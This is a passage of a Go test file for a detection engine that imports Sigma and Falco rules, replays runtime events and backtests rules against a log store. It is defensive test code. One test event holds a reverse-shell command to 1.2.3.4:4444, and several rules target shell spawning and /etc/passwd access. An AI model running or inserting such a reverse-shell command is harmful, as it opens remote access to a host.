  condition: not sel
`
	res, err := ImportSigmaYAML([]byte(raw))
	if err != nil {
		t.Fatalf("ImportSigmaYAML: %v", err)
	}
	if res.Imported != 2 || len(res.Rules) != 2 {
		t.Fatalf("expected two imported rules: %+v", res)
	}
	if res.Rules[0].ID != "dup" || res.Rules[1].ID != "dup-2" {
		t.Fatalf("unexpected dedup ids: %q %q", res.Rules[0].ID, res.Rules[1].ID)
	}
	foundDup := false
	foundUnknown := false
	for _, d := range res.Diagnostics {
		if d.Code == "duplicate_rule_id" && d.Severity == "warning" {
			foundDup = true
		}
		if d.Code == "unknown_top_level_field" && d.Severity == "warning" && d.Field == "unexpected_top" {
			foundUnknown = true
		}
	}
	if !foundDup || !foundUnknown {
		t.Fatalf("missing expected warning diagnostics: %+v", res.Diagnostics)
	}
	engine := mustCompile(t, res.Rules...)
	if hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Exe: "a"}), "dup") {
		t.Fatal("all of them should require all selections")
	}
	if hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Exe: "x"}), "dup-2") {
		t.Fatal("not sel should not match when sel matches")
	}
	if !hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Exe: "other"}), "dup-2") {
		t.Fatal("not sel should match when sel does not match")
	}
}

func TestFalcoImportAndMatrix(t *testing.T) {
	raw := `- list: shell_binaries
  items: [bash, sh, nope]
- macro: spawned
  condition: evt.type = execve
- macro: shell_proc
  condition: spawned and proc.name in (shell_binaries)
- rule: Shell With Args
  desc: test rule
  condition: shell_proc and proc.args contains -c and proc.cmdline contains payload
  output: shell
  priority: Warning
  tags: [mitre_T1059_004, shell]
- rule: Host Bind
  desc: bind on host
  condition: evt.type = bind and container.id = host and fd.dport > 1023 and fd.dport <= 65535 and user.uid exists
  output: bind
  priority: Critical
  tags: [T1571]
- rule: Container Dns
  desc: dns in container
  condition: evt.type = connect and container.id != host and fd.sip = 1.2.3.4 and fd.dport = 53
  output: dns
  priority: High
  enabled: false
- rule: Pmatch Paths
  desc: paths
  condition: proc.name = bash and fd.name pmatch (/usr/bin, /bin)
  output: path
  priority: High
- rule: Path Glob
  desc: glob
  condition: fd.name glob /etc/* or fd.name bglob /var/*
  output: glob
  priority: Low
- rule: Parent Field
  desc: parent
  condition: proc.pname = sshd and proc.exepath = /usr/bin/ls
  output: parent
  priority: Info
- rule: Priv Esc
  desc: priv
  condition: evt.type = setuid
  output: priv
  priority: Error
`
	res, err := ImportFalcoYAML([]byte(raw))
	if err != nil {
		t.Fatalf("ImportFalcoYAML: %v", err)
	}
	if res.Imported != 7 || res.Skipped != 0 || res.MacrosCount != 2 || res.ListsCount != 1 {
		t.Fatalf("unexpected falco import result: imported=%d skipped=%d macros=%d lists=%d diags=%+v", res.Imported, res.Skipped, res.MacrosCount, res.ListsCount, res.Diagnostics)
	}
	engine := mustCompile(t, res.Rules...)

	var disabled *bool
	for _, r := range res.Rules {
		if r.Title == "Container Dns" {
			disabled = r.Enabled
		}
	}
	if disabled == nil || *disabled {
		t.Fatal("enabled: false must be preserved")
	}
	if len(res.Rules[0].MITREAttack) != 1 || res.Rules[0].MITREAttack[0] != "T1059.004" {
		t.Fatalf("unexpected falco mitre tag: %+v", res.Rules[0].MITREAttack)
	}

	execEv := models.RuntimeEvent{Kind: "exec", Comm: "bash", Args: "/bin/bash -c payload"}
	if m := engine.EvaluateRuntime(execEv); !hasRule(m, "falco-shell-with-args") {
		t.Fatalf("macro/list expansion rule did not match: %v", ruleIDs(m))
	}
	noPayload := models.RuntimeEvent{Kind: "exec", Comm: "bash", Args: "/bin/bash -c other"}
	if hasRule(engine.EvaluateRuntime(noPayload), "falco-shell-with-args") {
		t.Fatal("proc.cmdline payload condition should reject")
	}
	weirdArgs := models.RuntimeEvent{Kind: "exec", Comm: "sh", Args: "/bin/sh -c payload"}
	if !hasRule(engine.EvaluateRuntime(weirdArgs), "falco-shell-with-args") {
		t.Fatal("sh list expansion did not match")
	}

	bindEv := models.RuntimeEvent{Kind: "net_bind", Comm: "nc", DestPort: 8080, UID: 0}
	fieldsBind := map[string]string{"container_id": "host", "uid": "0", "dest_port": "8080"}
	if m := engine.EvaluateRuntimeWithFields(bindEv, fieldsBind, true); !hasRule(m, "falco-host-bind") {
		t.Fatalf("host bind rule did not match: %v", ruleIDs(m))
	}
	fieldsLow := map[string]string{"container_id": "host", "uid": "0", "dest_port": "80"}
	if hasRule(engine.EvaluateRuntimeWithFields(bindEv, fieldsLow, true), "falco-host-bind") {
		t.Fatal("numeric lower bound failed")
	}
	if hasRule(engine.EvaluateRuntimeWithFields(bindEv, map[string]string{"container_id": "abc", "uid": "0", "dest_port": "8080"}, true), "falco-host-bind") {
		t.Fatal("container host sentinel should not match container id")
	}
	if hasRule(engine.EvaluateRuntime(bindEv), "falco-host-bind") {
		t.Fatal("unset container context must not match container.id = host")
	}
	if hasRule(engine.EvaluateRuntimeWithFields(bindEv, map[string]string{"container_id": "host"}, false), "falco-host-bind") {
		t.Fatal("missing uid must not satisfy user.uid exists")
	}

	dnsEv := models.RuntimeEvent{Kind: "net_connect", Comm: "curl", DestIP: "1.2.3.4", DestPort: 53, ContainerID: "abcdef123456"}
	if hasRule(engine.EvaluateRuntime(dnsEv), "falco-container-dns") {
		t.Fatal("disabled falco rule must not evaluate")
	}

	pathEv := models.RuntimeEvent{Kind: "file_open", Comm: "bash", FilePath: "/usr/bin/ls"}
	if m := engine.EvaluateRuntime(pathEv); !hasRule(m, "falco-pmatch-paths") {
		t.Fatalf("pmatch exact/prefix failed: %v", ruleIDs(m))
	}
	pathEv.FilePath = "/bin/sh"
	if !hasRule(engine.EvaluateRuntime(pathEv), "falco-pmatch-paths") {
		t.Fatal("pmatch prefix failed")
	}
	pathEv.FilePath = "/usr/bin2/ls"
	if hasRule(engine.EvaluateRuntime(pathEv), "falco-pmatch-paths") {
		t.Fatal("pmatch matched non component boundary")
	}

	if hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "file_open", FilePath: "/etc/ssl/cert"}), "falco-path-glob") {
		t.Fatal("glob must be path_glob and not cross slash")
	}
	if !hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "file_open", FilePath: "/etc/passwd"}), "falco-path-glob") {
		t.Fatal("glob should match /etc/passwd")
	}
	if !hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "file_open", FilePath: "/var/a/b"}), "falco-path-glob") {
		t.Fatal("bglob should cross slash")
	}

	parentEv := models.RuntimeEvent{Kind: "exec", Comm: "ls", Exe: "/usr/bin/ls"}
	if !hasRule(engine.EvaluateRuntimeWithFields(parentEv, map[string]string{"parent_comm": "sshd"}, true), "falco-parent-field") {
		t.Fatal("proc.pname field mapping failed")
	}
	privEv := models.RuntimeEvent{Kind: "priv_esc", Comm: "x"}
	if !hasRule(engine.EvaluateRuntime(privEv), "falco-priv-esc") {
		t.Fatal("setuid should map to priv_esc kind")
	}
	foundBroaden := false
	for _, d := range res.Diagnostics {
		if d.Code == "syscall_kind_broadening" && d.Severity == "warning" {
			foundBroaden = true
		}
	}
	if !foundBroaden {
		t.Fatalf("expected syscall_kind_broadening warning: %+v", res.Diagnostics)
	}
}

func TestFalcoRejectionsAndCycles(t *testing.T) {
	cases := []struct {
		name string
		raw  string
		code string
	}{
		{
			name: "unsupported_syscall",
			raw:  "- rule: Bad\n  desc: x\n  condition: evt.type = ptrace\n  output: x\n  priority: High\n",
			code: "unsupported_syscall",
		},
		{
			name: "unsupported_field_cip",
			raw:  "- rule: Bad\n  desc: x\n  condition: fd.cip = 1.2.3.4\n  output: x\n  priority: High\n",
			code: "unsupported_field",
		},
		{
			name: "unsupported_field_cport",
			raw:  "- rule: Bad\n  desc: x\n  condition: fd.cport = 53\n  output: x\n  priority: High\n",
			code: "unsupported_field",
		},
		{
			name: "unsupported_source",
			raw:  "- rule: Bad\n  desc: x\n  source: k8s_audit\n  condition: proc.name = bash\n  output: x\n  priority: High\n",
			code: "unsupported_source",
		},
		{
			name: "override",
			raw:  "- rule: Bad\n  desc: x\n  condition: proc.name = bash\n  output: x\n  priority: High\n  override:\n    condition: x\n",
			code: "override_unsupported",
		},
		{
			name: "exceptions",
			raw:  "- rule: Bad\n  desc: x\n  condition: proc.name = bash\n  output: x\n  priority: High\n  exceptions:\n    - name: ex\n",
			code: "exceptions_unsupported",
		},
		{
			name: "duplicate_macro",
			raw:  "- macro: m\n  condition: evt.type = execve\n- macro: m\n  condition: proc.name = bash\n",
			code: "duplicate_definition",
		},
		{
			name: "macro_cycle",
			raw:  "- macro: a\n  condition: b\n- macro: b\n  condition: a\n- rule: R\n  desc: x\n  condition: a\n  output: x\n  priority: High\n",
			code: "macro_cycle",
		},
		{
			name: "list_cycle",
			raw:  "- list: a\n  items: [b]\n- list: b\n  items: [a]\n- rule: R\n  desc: x\n  condition: proc.name in (a)\n  output: x\n  priority: High\n",
			code: "list_cycle",
		},
		{
			name: "unresolved_macro",
			raw:  "- rule: R\n  desc: x\n  condition: missing_macro\n  output: x\n  priority: High\n",
			code: "unresolved_macro",
		},
		{
			name: "unresolved_list",
			raw:  "- rule: R\n  desc: x\n  condition: proc.name in (missing_list)\n  output: x\n  priority: High\n",
			code: "unresolved_list",
		},
		{
			name: "empty_list_expansion",
			raw:  "- list: empty\n  items: []\n- rule: R\n  desc: x\n  condition: proc.name in (empty)\n  output: x\n  priority: High\n",
			code: "empty_expansion",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			res, err := ImportFalcoYAML([]byte(tc.raw))
			if err != nil {
				t.Fatalf("import error: %v", err)
			}
			wantSkipped := 1
			if tc.name == "duplicate_macro" {
				wantSkipped = 0
			}
			if res.Imported != 0 || res.Skipped != wantSkipped {
				t.Fatalf("expected rule skipped: %+v", res)
			}
			found := false
			for _, d := range res.Diagnostics {
				if d.Code == tc.code {
					found = true
				}
			}
			if !found {
				t.Fatalf("expected diagnostic code %q: %+v", tc.code, res.Diagnostics)
			}
		})
	}

	// Duplicate macro with append true and an explicit connector is accepted.
	appendRaw := "- macro: m\n  condition: evt.type = execve\n- macro: m\n  append: true\n  condition: or proc.name = bash\n- rule: R\n  desc: x\n  condition: m\n  output: x\n  priority: High\n"
	res, err := ImportFalcoYAML([]byte(appendRaw))
	if err != nil {
		t.Fatalf("append import error: %v", err)
	}
	if res.Imported != 1 || res.MacrosCount != 1 {
		t.Fatalf("append should merge: %+v", res)
	}
	eng := mustCompile(t, res.Rules...)
	if !hasRule(eng.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "bash"}), "falco-r") {
		t.Fatal("appended macro condition did not apply")
	}

	unknownKey := "- rule: R\n  desc: x\n  condition: proc.name = bash\n  output: x\n  priority: High\n  bogus_top_key: 1\n"
	if _, err := ImportFalcoYAML([]byte(unknownKey)); err == nil {
		t.Fatal("unknown falco key must fail strictly")
	}

	var deep strings.Builder
	for i := 0; i < 17; i++ {
		deep.WriteString("- macro: m" + itoa(i) + "\n  condition: ")
		if i == 16 {
			deep.WriteString("evt.type = execve\n")
		} else {
			deep.WriteString("m" + itoa(i+1) + "\n")
		}
	}
	deep.WriteString("- rule: Deep\n  desc: x\n  condition: m0\n  output: x\n  priority: High\n")
	res, err = ImportFalcoYAML([]byte(deep.String()))
	if err != nil {
		t.Fatalf("deep import error: %v", err)
	}
	foundDepth := false
	for _, d := range res.Diagnostics {
		if d.Code == "expansion_depth_exceeded" {
			foundDepth = true
		}
	}
	if !foundDepth {
		t.Fatalf("expected expansion depth diagnostic: %+v", res.Diagnostics)
	}

	// Byte budget is charged on repeated hits to memoized macros.
	longVal := strings.Repeat("a", 1000)
	bigMacro := "- macro: big\n  condition: proc.name = \"" + longVal + "\"\n- rule: Many\n  desc: x\n  condition: "
	parts := make([]string, 40)
	for i := range parts {
		parts[i] = "big"
	}
	bigRaw := bigMacro + strings.Join(parts, " and ") + "\n  output: x\n  priority: High\n"
	res, err = ImportFalcoYAML([]byte(bigRaw))
	if err != nil {
		t.Fatalf("big import error: %v", err)
	}
	foundBytes := false
	for _, d := range res.Diagnostics {
		if d.Code == "expanded_byte_limit" {
			foundBytes = true
		}
	}
	if res.Imported != 0 || !foundBytes {
		t.Fatalf("expected byte limit skip: %+v", res)
	}

	// Token budget across repeated macro expansions.
	smallMacro := "- macro: m\n  condition: evt.type in (execve, execveat)\n- rule: T\n  desc: x\n  condition: "
	parts = make([]string, 60)
	for i := range parts {
		parts[i] = "m"
	}
	tokRaw := smallMacro + strings.Join(parts, " and ") + "\n  output: x\n  priority: High\n"
	res, err = ImportFalcoYAML([]byte(tokRaw))
	if err != nil {
		t.Fatalf("token import error: %v", err)
	}
	foundTokens := false
	for _, d := range res.Diagnostics {
		if d.Code == "expanded_token_limit" {
			foundTokens = true
		}
	}
	if res.Imported != 0 || !foundTokens {
		t.Fatalf("expected token limit skip: %+v", res)
	}

	// Clause budget for pmatch expansion.
	var paths []string
	for i := 0; i < 65; i++ {
		paths = append(paths, "'/p"+itoa(i)+"'")
	}
	clauseRaw := "- rule: ManyPaths\n  desc: x\n  condition: fd.name pmatch (" + strings.Join(paths, ", ") + ")\n  output: x\n  priority: High\n"
	res, err = ImportFalcoYAML([]byte(clauseRaw))
	if err != nil {
		t.Fatalf("clause import error: %v", err)
	}
	foundClause := false
	for _, d := range res.Diagnostics {
		if d.Code == "clause_limit" {
			foundClause = true
		}
	}
	if res.Imported != 0 || !foundClause {
		t.Fatalf("expected clause limit skip: %+v", res)
	}
}

func itoa(v int) string {
	if v == 0 {
		return "0"
	}
	var digits []byte
	for v > 0 {
		digits = append([]byte{byte('0' + v%10)}, digits...)
		v /= 10
	}
	return string(digits)
}

func TestFalcoOperatorsAndTrail(t *testing.T) {
	raw := `- rule: IC
  desc: x
  condition: fd.name icontains SECRET and fd.name startswith /etc and fd.name endswith .key and proc.name bglob sh* and user.name = root
  output: x
  priority: High
- rule: NotIn
  desc: x
  condition: proc.name not in (bash, sh) and fd.name glob /tmp/*
  output: x
  priority: High
- rule: Exists
  desc: x
  condition: user.uid exists and proc.args exists
  output: x
  priority: High
`
	res, err := ImportFalcoYAML([]byte(raw))
	if err != nil {
		t.Fatalf("ImportFalcoYAML: %v", err)
	}
	if res.Imported != 3 {
		t.Fatalf("expected 3 imported: %+v", res)
	}
	engine := mustCompile(t, res.Rules...)
	ev := models.RuntimeEvent{Kind: "exec", Comm: "sh", FilePath: "/etc/ssl/SECRET.key", Args: "sh -x"}
	if m := engine.EvaluateRuntimeWithFields(ev, map[string]string{"actor": "root"}, true); !hasRule(m, "falco-ic") {
		t.Fatalf("icontains/startswith/endswith/bglob failed: %v", ruleIDs(m))
	}
	if hasRule(engine.EvaluateRuntime(ev), "falco-ic") {
		t.Fatal("missing actor should not match user.name")
	}
	notInEv := models.RuntimeEvent{Kind: "file_open", Comm: "curl", FilePath: "/tmp/a"}
	if m := engine.EvaluateRuntime(notInEv); !hasRule(m, "falco-notin") {
		t.Fatalf("not in / glob failed: %v", ruleIDs(m))
	}
	notInEv.FilePath = "/tmp/a/b"
	if hasRule(engine.EvaluateRuntime(notInEv), "falco-notin") {
		t.Fatal("glob mapped to path_glob must not cross slash")
	}
	if hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "file_open", Comm: "bash", FilePath: "/tmp/a"}), "falco-notin") {
		t.Fatal("not in should negate list match")
	}
	existsEv := models.RuntimeEvent{Kind: "exec", Comm: "x", Args: "x -a"}
	if !hasRule(engine.EvaluateRuntime(existsEv), "falco-exists") {
		t.Fatal("exists predicates failed")
	}
	if hasRule(engine.EvaluateRuntime(models.RuntimeEvent{Kind: "exec", Comm: "x", Args: "x"}), "falco-exists") {
		t.Fatal("proc.args should be absent without argv tail")
	}
}

type scriptedLogStore struct {
	pages     map[string]models.LogQueryResult
	fallback  models.LogQueryResult
	queries   []models.LogQuery
	queryErr  error
	appendErr error
	queryFn   func(context.Context, models.LogQuery) (models.LogQueryResult, error)
}

func (s *scriptedLogStore) Driver() string { return "scripted" }

func (s *scriptedLogStore) Append(ctx context.Context, workspaceID string, events []models.SecurityLogEvent) error {
	return s.appendErr
}

func (s *scriptedLogStore) Query(ctx context.Context, workspaceID string, q models.LogQuery) (models.LogQueryResult, error) {
	s.queries = append(s.queries, q)
	if s.queryFn != nil {
		return s.queryFn(ctx, q)
	}
	if s.queryErr != nil {
		return models.LogQueryResult{}, s.queryErr
	}
	if s.pages != nil {
		if res, ok := s.pages[q.Cursor]; ok {
			return res, nil
		}
	}
	return s.fallback, nil
}

func (s *scriptedLogStore) Stats(ctx context.Context, workspaceID string) (models.LogStoreStats, error) {
	return models.LogStoreStats{}, nil
}

func (s *scriptedLogStore) Prune(ctx context.Context, retentionDays int) (int, error) { return 0, nil }
func (s *scriptedLogStore) Close() error                                              { return nil }

var _ logstore.LogStore = (*scriptedLogStore)(nil)

func TestShadowReplayJSONL(t *testing.T) {
	falcoYAML := `- rule: Bash Exec
  desc: bash
  condition: proc.name = bash
  output: x
  priority: High
  tags: [mitre_T1059_004]
- rule: Root UID
  desc: root
  condition: user.uid = 0
  output: x
  priority: High
`
	imported, err := ImportFalcoYAML([]byte(falcoYAML))
	if err != nil {
		t.Fatalf("ImportFalcoYAML: %v", err)
	}
	ts := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	events := []any{
		models.RuntimeEvent{ID: "e1", HostID: "h1", Hostname: "host1", Timestamp: ts, Kind: "exec", Comm: "bash", UID: 0, ContainerID: "c1", Args: "bash"},
		map[string]any{"id": "e2", "host_id": "h1", "hostname": "host1", "timestamp": ts, "kind": "priv_esc", "comm": "evil", "container_id": "c1"},
		map[string]any{"id": "e3", "host_id": "h1", "hostname": "host1", "timestamp": ts, "kind": "exec", "comm": "bash", "container_id": "c1"},
		models.RuntimeEvent{ID: "e4", HostID: "h1", Timestamp: ts, Kind: "exec", Comm: "bash", UID: 1000, RuleID: ebpf.RuleAgenticReconBurst},
		models.SecurityLogEvent{ID: "e5", HostID: "h1", Timestamp: ts, Source: "syslog", Category: "firewall", Message: "bash"},
		models.SecurityLogEvent{
			ID: "e6", HostID: "h2", Hostname: "host2", Timestamp: ts, Source: "ebpf", Category: "exec", Process: "bash",
			Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "1000", "args": "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "container_id": "c2"},
		},
		models.RuntimeEvent{ID: "e7", HostID: "h2", Timestamp: ts, Kind: "priv_esc", Comm: "evil", UID: 0},
	}
	var buf bytes.Buffer
	for _, ev := range events {
		line, err := json.Marshal(ev)
		if err != nil {
			t.Fatalf("marshal: %v", err)
		}
		buf.Write(line)
		buf.WriteByte('\n')
	}
	report, err := ShadowReplayJSONL(context.Background(), imported.Rules, &buf, ShadowReplayOptions{MaxEvents: 100})
	if err != nil {
		t.Fatalf("ShadowReplayJSONL: %v", err)
	}
	if report.EventsScanned != 5 {
		t.Fatalf("EventsScanned=%d want 5", report.EventsScanned)
	}
	if report.NonRuntimeSkipped != 1 || report.SyntheticSkipped != 1 || report.ParseErrors != 0 {
		t.Fatalf("skips: nonruntime=%d synthetic=%d parse=%d", report.NonRuntimeSkipped, report.SyntheticSkipped, report.ParseErrors)
	}
	if report.FalcoRulesEvaluated != 2 {
		t.Fatalf("FalcoRulesEvaluated=%d", report.FalcoRulesEvaluated)
	}
	if report.FalcoMatchedEvents != 4 || report.BuiltinMatchedEvents != 2 {
		t.Fatalf("event matches: falco=%d builtin=%d", report.FalcoMatchedEvents, report.BuiltinMatchedEvents)
	}
	if report.OverlapEvents != 2 || report.FalcoOnlyEvents != 2 || report.BuiltinOnlyEvents != 0 {
		t.Fatalf("overlap decomposition: overlap=%d falcoOnly=%d builtinOnly=%d", report.OverlapEvents, report.FalcoOnlyEvents, report.BuiltinOnlyEvents)
	}
	if report.FalcoTotalHits != 5 {
		t.Fatalf("FalcoTotalHits=%d want 5", report.FalcoTotalHits)
	}
	if report.VulnfrogBuiltinHits != 2 {
		t.Fatalf("VulnfrogBuiltinHits=%d want 2", report.VulnfrogBuiltinHits)
	}
	if report.NoiseDelta != report.FalcoTotalHits-report.VulnfrogBuiltinHits {
		t.Fatalf("NoiseDelta=%d", report.NoiseDelta)
	}
	if !summaryHitCount(report.PerFalcoRule, "falco-root-uid", 2) {
		t.Fatalf("root uid summary wrong: %+v", report.PerFalcoRule)
	}
	if !summaryHitCount(report.PerBuiltinRule, ebpf.RuleReverseShell, 1) || !summaryHitCount(report.PerBuiltinRule, ebpf.RuleUnexpectedPrivEsc, 1) {
		t.Fatalf("builtin summaries wrong: %+v", report.PerBuiltinRule)
	}
	ag := report.AttackGraphContext
	if ag.DistinctHosts != 2 || ag.DistinctContainers != 2 {
		t.Fatalf("attack graph hosts/containers: %+v", ag)
	}
	if len(ag.MITRETechniques) == 0 || len(ag.BuiltinMITRECovered) == 0 {
		t.Fatalf("attack graph mitre empty: %+v", ag)
	}
	if ag.StageBreakdown[ebpf.StageReverseShell] == 0 || ag.StageBreakdown[ebpf.StagePrivEsc] == 0 {
		t.Fatalf("stage breakdown missing: %+v", ag.StageBreakdown)
	}
	if len(ag.EnrichedHostSummaries) != 2 {
		t.Fatalf("host summaries: %+v", ag.EnrichedHostSummaries)
	}
	for _, brief := range ag.EnrichedHostSummaries {
		if brief.HostID == "" || brief.FalcoHits == 0 {
			t.Fatalf("unexpected host brief: %+v", brief)
		}
		if brief.HostID == "h2" && brief.BuiltinHits != 2 {
			t.Fatalf("h2 builtin hits wrong: %+v", brief)
		}
	}
}

func summaryHitCount(summaries []RuleBacktestSummary, ruleID string, want int) bool {
	for _, s := range summaries {
		if s.RuleID == ruleID {
			return s.HitCount == want
		}
	}
	return false
}

func hasRuleSummary(summaries []RuleBacktestSummary, ruleID string, want int) bool {
	return summaryHitCount(summaries, ruleID, want)
}

func TestShadowReplayMalformedAndLimits(t *testing.T) {
	imported, err := ImportFalcoYAML([]byte("- rule: Any\n  desc: x\n  condition: proc.name = bash\n  output: x\n  priority: High\n"))
	if err != nil {
		t.Fatalf("import: %v", err)
	}
	malformed := "{not json}\n"
	report, err := ShadowReplayJSONL(context.Background(), imported.Rules, strings.NewReader(malformed), ShadowReplayOptions{MaxMalformedBytes: 4})
	if err != nil {
		t.Fatalf("shadow malformed: %v", err)
	}
	if report.ParseErrors != 1 || !report.Truncated || report.TruncatedReason != "malformed_input_limit" {
		t.Fatalf("malformed handling: %+v", report)
	}
	validLine, _ := json.Marshal(models.RuntimeEvent{ID: "1", Kind: "exec", Comm: "bash", UID: 1000})
	input := string(validLine) + "\n" + string(validLine) + "\n"
	report, err = ShadowReplayJSONL(context.Background(), imported.Rules, strings.NewReader(input), ShadowReplayOptions{MaxEvents: 1})
	if err != nil {
		t.Fatalf("shadow max events: %v", err)
	}
	if !report.Truncated || report.TruncatedReason != "max_events" || report.EventsScanned != 1 {
		t.Fatalf("max events wrong: %+v", report)
	}
	report, err = ShadowReplayJSONL(context.Background(), imported.Rules, strings.NewReader(string(validLine)+"\n"), ShadowReplayOptions{MaxEvents: 1})
	if err != nil {
		t.Fatalf("shadow exact max: %v", err)
	}
	if report.Truncated || report.EventsScanned != 1 {
		t.Fatalf("exact max must not truncate: %+v", report)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := ShadowReplayJSONL(ctx, imported.Rules, strings.NewReader(string(validLine)+"\n"), ShadowReplayOptions{}); !errors.Is(err, context.Canceled) {
		t.Fatalf("expected context canceled, got %v", err)
	}
}

func TestShadowReplayLogStorePagination(t *testing.T) {
	imported, err := ImportFalcoYAML([]byte("- rule: Bash Exec\n  desc: x\n  condition: proc.name = bash\n  output: x\n  priority: High\n"))
	if err != nil {
		t.Fatalf("import: %v", err)
	}
	ts := time.Now().UTC()
	ev := models.SecurityLogEvent{
		ID: "e1", HostID: "h1", Hostname: "host1", Timestamp: ts, Source: "ebpf", Category: "exec", Process: "bash",
		Fields: map[string]string{"kind": "exec", "comm": "bash", "uid": "1000"},
	}
	nonRuntime := models.SecurityLogEvent{ID: "e2", HostID: "h1", Timestamp: ts, Source: "syslog", Message: "x"}
	ls := &scriptedLogStore{pages: map[string]models.LogQueryResult{
		"":   {Events: nil, NextCursor: "p2"},
		"p2": {Events: []models.SecurityLogEvent{nonRuntime, ev}, Partial: true, Warnings: []string{"partial warning"}},
	}}
	report, err := ShadowReplayLogStore(context.Background(), imported.Rules, ls, "ws", ShadowReplayOptions{})
	if err != nil {
		t.Fatalf("ShadowReplayLogStore: %v", err)
	}
	if len(ls.queries) != 2 || ls.queries[0].Cursor != "" || ls.queries[1].Cursor != "p2" || ls.queries[0].Source != "ebpf" {
		t.Fatalf("pagination queries wrong: %+v", ls.queries)
	}
	if report.EventsScanned != 1 || report.NonRuntimeSkipped != 1 || report.FalcoMatchedEvents != 1 {
		t.Fatalf("report counts wrong: %+v", report)
	}
	if !report.Partial || len(report.Warnings) != 1 || report.Warnings[0] != "partial warning" {
		t.Fatalf("partial/warnings not propagated: %+v", report)
	}

	repeated := &scriptedLogStore{pages: map[string]models.LogQueryResult{
		"":   {NextCursor: "c1"},
		"c1": {NextCursor: "c1"},
	}}
	report, err = ShadowReplayLogStore(context.Background(), imported.Rules, repeated, "ws", ShadowReplayOptions{})
	if err != nil {
		t.Fatalf("repeated cursor: %v", err)
	}
	if !report.Truncated || report.TruncatedReason != "repeated_cursor" {
		t.Fatalf("repeated cursor not detected: %+v", report)
	}
	if len(repeated.queries) != 2 {
		t.Fatalf("expected 2 queries on repeated cursor, got %d", len(repeated.queries))
	}
}

func TestBacktestSourceCanonicalization(t *testing.T) {
	if got := CanonicalizeSource("\x00  RuNtImE \x00"); got != "runtime" {
		t.Fatalf("CanonicalizeSource=%q", got)
	}
	logRule := Rule{ID: "log-root", Title: "log", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}}
	runtimeRule := Rule{ID: "rt-root", Title: "rt", Severity: models.SeverityHigh, Source: SourceRuntime, Condition: Condition{Field: "uid", Op: OpEq, Value: 0}}
	engine := mustCompile(t, logRule, runtimeRule)

	for _, bad := range []BacktestOptions{{Source: " \x00AUDIT "}, {Source: "runtime"}, {Source: "ebpf"}} {
		if _, err := BacktestLogStore(context.Background(), engine, &scriptedLogStore{}, "ws", bad); err == nil {
			t.Fatalf("expected source rejection for %+v", bad)
		}
	}

	ts := time.Now().UTC()
	ls := &scriptedLogStore{fallback: models.LogQueryResult{Events: []models.SecurityLogEvent{
		{ID: "audit1", Source: " \x00AUDIT ", Actor: "root", Timestamp: ts},
		{ID: "ebpf1", Source: "\x00EBPF ", Actor: "root", Timestamp: ts, Category: "exec", Process: "bash", Fields: map[string]string{"uid": "0", "comm": "bash", "kind": "exec"}},
		{ID: "log1", Source: "SYSLOG", Actor: "root", Timestamp: ts},
	}}}
	rep, err := BacktestLogStore(context.Background(), engine, ls, "ws", BacktestOptions{AllowRuntimeEvents: false})
	if err != nil {
		t.Fatalf("backtest: %v", err)
	}
	if rep.EventsScanned != 1 || rep.TotalMatches != 1 || rep.PerRule[0].RuleID != "log-root" {
		t.Fatalf("audit/ebpf filtering wrong: %+v", rep)
	}
	if len(ls.queries) != 1 || ls.queries[0].Source != "" {
		t.Fatalf("unexpected query: %+v", ls.queries)
	}

	ls = &scriptedLogStore{fallback: models.LogQueryResult{Events: []models.SecurityLogEvent{
		{ID: "ebpf1", Source: "\x00EBPF ", Timestamp: ts, Category: "exec", Process: "bash", Fields: map[string]string{"uid": "0", "comm": "bash", "kind": "exec"}},
		{ID: "audit1", Source: "audit", Actor: "root", Timestamp: ts},
	}}}
	rep, err = BacktestLogStore(context.Background(), engine, ls, "ws", BacktestOptions{Source: " RUNTIME ", AllowRuntimeEvents: true})
	if err != nil {
		t.Fatalf("runtime backtest: %v", err)
	}
	if len(ls.queries) != 1 || ls.queries[0].Source != "ebpf" {
		t.Fatalf("request source not canonicalized: %+v", ls.queries[0])
	}
	if rep.EventsScanned != 1 || !hasRuleSummary(rep.PerRule, "rt-root", 1) {
		t.Fatalf("runtime evaluation wrong: %+v", rep)
	}
	foundRT := false
	for _, summary := range rep.PerRule {
		if summary.RuleID == "rt-root" {
			foundRT = true
			if len(summary.Samples) != 1 || summary.Samples[0].Source != "ebpf" {
				t.Fatalf("sample source not canonicalized: %+v", summary.Samples)
			}
		}
	}
	if !foundRT {
		t.Fatalf("runtime summary missing: %+v", rep.PerRule)
	}

	// opts.Source filter is enforced on returned events too.
	ls = &scriptedLogStore{fallback: models.LogQueryResult{Events: []models.SecurityLogEvent{
		{ID: "a", Source: "syslog", Actor: "root", Timestamp: ts},
		{ID: "b", Source: "firewall", Actor: "root", Timestamp: ts},
	}}}
	rep, err = BacktestLogStore(context.Background(), engine, ls, "ws", BacktestOptions{Source: "FIREWALL"})
	if err != nil {
		t.Fatalf("filter backtest: %v", err)
	}
	if rep.EventsScanned != 1 || rep.PerRule[0].Samples[0].EventID != "b" {
		t.Fatalf("returned source filter wrong: %+v", rep)
	}
}

func TestBacktestPaginationAndPartial(t *testing.T) {
	engine := mustCompile(t, Rule{ID: "r", Title: "r", Severity: models.SeverityLow, Source: SourceLogs, Condition: Condition{Field: "actor", Op: OpEq, Value: "root"}})
	ts := time.Now().UTC()
	ls := &scriptedLogStore{pages: map[string]models.LogQueryResult{
		"":   {Events: []models.SecurityLogEvent{}, NextCursor: "c1", Partial: true, Warnings: []string{"w1"}},
		"c1": {Events: []models.SecurityLogEvent{{ID: "ev", Actor: "root", Source: "syslog", HostID: "h1", Timestamp: ts}}, Partial: false, Warnings: []string{"w2"}},
	}}
